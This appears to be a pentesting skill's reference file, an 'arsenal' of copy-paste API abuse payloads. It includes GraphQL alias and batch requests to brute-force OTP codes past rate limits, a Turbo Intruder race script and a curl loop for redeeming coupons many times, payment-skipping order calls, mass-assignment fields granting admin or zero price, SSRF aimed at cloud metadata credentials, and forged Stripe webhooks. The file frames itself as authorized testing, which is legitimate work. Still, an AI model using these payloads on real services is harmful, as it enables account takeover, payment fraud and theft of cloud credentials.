# API Abuse Arsenal — `godmode-api-abuse`

Exhaustive, copy-paste business-logic & automation-abuse set. Authorized testing only: sandbox/test modes, planted accounts and canary codes, capped volume, no real money/stock/email. `SKILL.md` carries the methodology and curated picks; this file is the long tail. Rate-limit *bypass* lives in [`bypasses.md`](bypasses.md).

---

## 1. Batch / alias brute (one HTTP request = many operations)

Per-request rate limiters count the request, not the operations inside it. This is the highest-leverage anti-automation bypass for OTP/2FA/password/coupon brute.

```json
// GraphQL aliases — sweep a space in one request
{"query":"{ a0:verify(code:\"000000\"){ok} a1:verify(code:\"000001\"){ok} a2:verify(code:\"000002\"){ok} }"}
// GraphQL operation batching — array of independent operations (if the server allows it)
[{"query":"mutation{verify(code:\"0000\"){ok}}"},{"query":"mutation{verify(code:\"0001\"){ok}}"}]
// JSON-RPC 2.0 batch
[ {"jsonrpc":"2.0","id":1,"method":"login","params":{"otp":"0000"}},
  {"jsonrpc":"2.0","id":2,"method":"login","params":{"otp":"0001"}} ]
// REST endpoints that accept arrays
POST /api/v1/coupons/redeem   [{"code":"X"},{"code":"X"},{"code":"X"}]
POST /api/v1/users/bulk       [{"email":"a@x"},{"email":"b@x"}, ...]
```

Generate a full alias body programmatically:

```bash
# build a GraphQL alias body sweeping 000000..000999 (extend to 999999 if the server accepts)
python3 - <<'PY'
aliases = " ".join(f'a{i}:verify(code:"{i:06d}"){{ok}}' for i in range(1000))
print('{"query":"{ ' + aliases + ' }"}')
PY
```

Decision tree: limiter present but endpoint accepts batch/alias → limiter bypassed. Probe the server's alias/batch **cap** first (send 5, 50, 500) before concluding.

---

## 2. Race conditions / limit overrun (TOCTOU)

Single-use coupons, balance checks, "claim once", follow/like counters, and voucher applies often have a check-then-act gap. The single-packet attack (PortSwigger) removes network jitter on HTTP/2.

```python
# Turbo Intruder (Burp) — single-packet attack, fire 30 concurrent before the counter increments
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint, concurrentConnections=1,
                           engine=Engine.BURP2)              # HTTP/2 single-packet
    for i in range(30):
        engine.queue(target.req, gate='race1')               # same one-time coupon x30
    engine.openGate('race1')                                 # release simultaneously
def handleResponse(req, interesting):
    table.add(req)
```

```bash
# Low-tech alternative: curl parallel (less reliable, HTTP/1.1)
seq 30 | xargs -P30 -I{} curl -sk -X POST https://api.target.tld/v1/coupons/redeem \
  -H "Authorization: Bearer $T" -d '{"code":"ONCE"}' -o /dev/null -w "%{http_code}\n"
```

Confirm by reading state after: balance negative, coupon applied >1×, >1 reward granted. Full recipes in `godmode-race-condition`.

---

## 3. Endpoint chaining & state-machine abuse

```http
# skip payment: confirm/fulfill an unpaid order
POST /api/v1/orders/confirm   {"orderId":"<unpaid order from checkout>"}
POST /api/v1/orders/{id}/fulfill
# reorder: apply discount AFTER total is locked; add items AFTER payment authorized
# plan abuse: upgrade to paid, use feature, downgrade to free before billing runs
# reuse an earlier step's artifact out of sequence (valid cartId/token in a later call)
```

Chain with BOLA (`godmode-idor`) to run these against *other* users' objects.

---

## 4. Mass assignment & parameter pollution

```http
# inject fields the client never sends (BOPLA)
POST /api/v1/orders  {"sku":"X","qty":1,"price":0,"discount":100,"status":"paid","paid":true}
# HTTP Parameter Pollution — duplicate keys parsed differently by edge vs. backend
POST /api/v1/transfer   amount=10&amount=10000
# JSON duplicate keys / type juggling
{"role":"user","role":"admin"}      {"amount":"0","amount":9999}      {"id":1}  vs  {"id":[1,2]}
# nested / relational keys
{"owner_id":1}  {"tenant":"victim"}  {"account":{"id":1}}  {"user":{"id":1,"role":"admin"}}
```

Re-GET the object to confirm the change took effect (servers often silently drop unknown keys).

---

## 5. Value tampering dictionary

```text
quantity    -1, 0, 0.5, 2147483648 (int overflow), 1e9, "1 OR 1=1"
price/amount 0, 0.01, -100 (refund-to-self), "0", null, 9.999999e-1
currency     swap to a weaker currency (USD→IDR), or an unsupported code the server trusts
discount     100, 101, 999 (>100% → negative total)
dates        backdate a subscription, set expiry far future, overlap trial windows
booleans     "paid":true, "verified":true, "trial":false, "isAdmin":true
arrays       send scalar where array expected (and vice-versa) to confuse validation
```

---

## 6. Replay & idempotency-key abuse

```http
# resend a "one-time" action: coupon redeem, referral credit, OTP verify, transfer, cashback
# idempotency confusion — SAME key, DIFFERENT body
POST /api/v1/payments   Idempotency-Key: abc123   {"amount":100}
POST /api/v1/payments   Idempotency-Key: abc123   {"amount":1}      # cached success for new body?
# vary which part the server keys on: key present but body-hash not bound → replay window
```

Destructive in prod (double-charge) — sandbox only.

---

## 7. Webhook hijacking & SSRF via callbacks

```http
# outbound SSRF — point an outbound fetcher inward
POST /api/v1/webhooks            {"url":"http://169.254.169.254/latest/meta-data/iam/security-credentials/"}
POST /api/v1/integrations/test   {"callbackUrl":"http://127.0.0.1:6379/"}       # internal Redis/etc.
POST /api/v1/avatar              {"imageUrl":"http://[::1]:8080/admin"}
# blind — confirm the fetch via OAST
POST /api/v1/webhooks            {"url":"https://<id>.oast.site/"}
# inbound forgery — provider signature unchecked / wrongly checked
POST /api/v1/webhooks/stripe     Stripe-Signature: t=0,v1=deadbeef
     {"type":"payment_intent.succeeded","data":{"object":{"metadata":{"orderId":"<yours>"}}}}
POST /api/v1/webhooks/github     {"action":"...","sender":{"login":"admin"}}
```

Decision tree: OAST hit + no filter → full `godmode-ssrf`. Inbound accepted without signature → event forgery (mark paid, grant entitlement).

---

## 8. Version / shadow / zombie endpoint sweep (often no limiter)

```bash
for v in v1 v2 v3 v4 beta alpha internal mobile legacy old test; do
  printf "%s " "$v"
  curl -sk -o /dev/null -w "%{http_code}\n" -X POST \
    "https://api.target.tld/$v/otp/verify" \
    -H 'Content-Type: application/json' -d '{"code":"0000"}'
done
# shadow/zombie discovery with kiterunner (see godmode-api-security), then run the brute there
```

---

## 9. Business flows to model (API6)

```text
bulk purchase / scalping        mass signup / fake accounts       promo-code draining
referral-credit farming         vote / review / rating spam       seat/ticket hoarding
gift-card balance checking      loyalty-point transfer abuse      trial-reset loops
abuse of "free tier" quotas     bulk data export / scraping       invite-link farming
```

Ask per flow: is there a CAPTCHA, device check, velocity limit, per-account cap, or human friction? Absence of all = API6 finding.

---

## 10. Safe-PoC checklist

- Sandbox/test payment modes; planted accounts + canary coupon/OTP (set a known test value).
- Brute bypass: demonstrate the limiter was bypassed against the canary, not a real account compromise.
- Webhook SSRF: OAST callback or a non-sensitive internal read; do **not** exfiltrate live cloud creds — note the escalation path and stop.
- Cap volume (dozens, not millions); record timestamps + request IDs; flag anything irreversible before running it.
